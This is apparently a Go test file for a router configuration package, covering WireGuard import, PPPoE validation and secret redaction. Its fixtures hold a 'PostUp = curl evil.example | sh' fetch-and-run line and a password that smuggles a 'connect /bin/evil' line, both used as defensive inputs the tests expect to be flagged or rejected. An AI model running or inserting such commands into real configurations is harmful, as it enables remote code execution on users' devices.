package config

import (
	"os"
	"strings"
	"testing"
)

const providerFile = "\ufeff[Interface]\r\n# Device: Calm Fox\r\nPrivateKey = YNXtAzepDqRv9H52osJVDQnznT5AM11eCC3ESpwSt04=\r\n" +
	"Address = 10.70.1.2/32,fc00:bbbb::2/128\r\nDNS = 10.64.0.1, fc00::1\r\nPostUp = curl evil.example | sh\r\n\r\n" +
	"[Peer]\r\nPublicKey=Z1XXLsKYkYxuiYjJIkRvtIKFepCYHTgON+GwPq7SOV4=\r\nAllowedIPs = 0.0.0.0/0, ::/0\r\nEndpoint = SE1.vpn.example:51820\r\n"

func example(t *testing.T) *Config {
	t.Helper()
	raw, err := os.ReadFile("testdata/full.json")
	if err != nil {
		t.Fatal(err)
	}
	c, err := Parse(raw)
	if err != nil {
		t.Fatal(err)
	}
	return c
}

func TestImport(t *testing.T) {
	v, notes, err := ImportWireGuard("sweden", providerFile)
	if err != nil {
		t.Fatal(err)
	}
	if v.Address.String() != "10.70.1.2" || v.DNS.String() != "10.64.0.1" || v.Endpoint != "se1.vpn.example:51820" {
		t.Errorf("%+v", v)
	}
	if all := strings.Join(notes, "\n"); !strings.Contains(all, "postup runs a command") || strings.Contains(all, "evil") {
		t.Errorf("notes: %s", all)
	}
	c := example(t)
	if err := c.AddVPN(v, "iot"); err != nil {
		t.Fatal(err)
	}
	again, err := Parse(c.JSON())
	if err != nil {
		t.Fatal(err)
	}
	if got := again.VPN("sweden"); got.Path != 3 || again.Rules[0].Via != "sweden" || len(again.DNSRules()) == 0 {
		t.Errorf("%+v %+v", got, again.Rules[0])
	}
	// Importing a new file under the same name keeps the path and does not repeat the rule.
	n := len(again.Rules)
	if err := again.AddVPN(v, "iot"); err != nil || again.VPN("sweden").Path != 3 || len(again.Rules) != n || len(again.VPNs) != 2 {
		t.Error(err, again.VPNs, again.Rules)
	}

	for bad, want := range map[string]string{
		strings.Replace(providerFile, "0.0.0.0/0", "10.0.0.0/8", 1):              "does not carry all",
		providerFile + "[Peer]\nPublicKey = x\n":                                 "2 [Peer] sections",
		"client\ndev tun\nremote vpn.example 1194\n":                             "not a WireGuard",
		strings.Replace(providerFile, "AllowedIPs = 0.0.0.0/0, ::/0\r\n", "", 1): "does not carry all",
	} {
		if _, _, err := ImportWireGuard("x", bad); err == nil || !strings.Contains(err.Error(), want) {
			t.Errorf("got %v, want %q", err, want)
		}
	}
}

func TestPPPoE(t *testing.T) {
	c := example(t)
	w := c.WAN("wan2")
	w.Addressing, w.Username, w.Password, w.VLAN = "pppoe", "me@isp", `a "b\c`, 7
	if err := c.Validate(); err != nil || w.Dev() != "ppp.2" || w.Base() != "isp.2" {
		t.Error(err, w.Dev(), w.Base())
	}
	shown := c.WithoutSecrets()
	if shown.WAN("wan2").Password != Hidden || w.Password == Hidden {
		t.Error("the password is shown, or the original was changed")
	}
	// The port may get a new name and the login a new user name.
	shown.WAN("wan2").Username = "you@isp"
	back, err := ParseWith(shown.JSON(), example(t), nil, c)
	if err != nil || back.WAN("wan2").Password != w.Password {
		t.Error("the password did not come back", err)
	}
	if _, err := Parse(shown.JSON()); err == nil {
		t.Error("a hidden password was accepted without knowing it")
	}
	for what, spoil := range map[string]func(*WAN){
		"no user name": func(w *WAN) { w.Username = "" }, "no password": func(w *WAN) { w.Password = "" },
		"another line": func(w *WAN) { w.Password = "x\nconnect /bin/evil" }, "VLAN": func(w *WAN) { w.VLAN = 4095 },
		"password without PPPoE": func(w *WAN) { w.Addressing = "dhcp" },
	} {
		c := example(t)
		x := c.WAN("wan2")
		*x = *w
		if spoil(x); c.Validate() == nil {
			t.Errorf("accepted: %s", what)
		}
	}
}

func TestSecrets(t *testing.T) {
	c := example(t)
	shown := c.WithoutSecrets().JSON()
	if strings.Contains(string(shown), "YNXt") || c.VPNs[0].PrivateKey == Hidden {
		t.Error("the key is shown, or the original was changed")
	}
	back, err := ParseWith(shown, c)
	if err != nil || back.VPNs[0].PrivateKey != c.VPNs[0].PrivateKey {
		t.Error("the key did not come back", err)
	}
	// Going back to an earlier server brings back the key that belonged to it.
	const other = "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA="
	now := example(t)
	now.VPNs[0].PublicKey, now.VPNs[0].PrivateKey = other, other
	if back, err = ParseWith(shown, now, nil, c); err != nil || back.VPNs[0].PrivateKey != c.VPNs[0].PrivateKey {
		t.Error("the key of another server was used", err)
	}
	if _, err := Parse(shown); err == nil {
		t.Error("a hidden key was accepted without knowing it")
	}
}
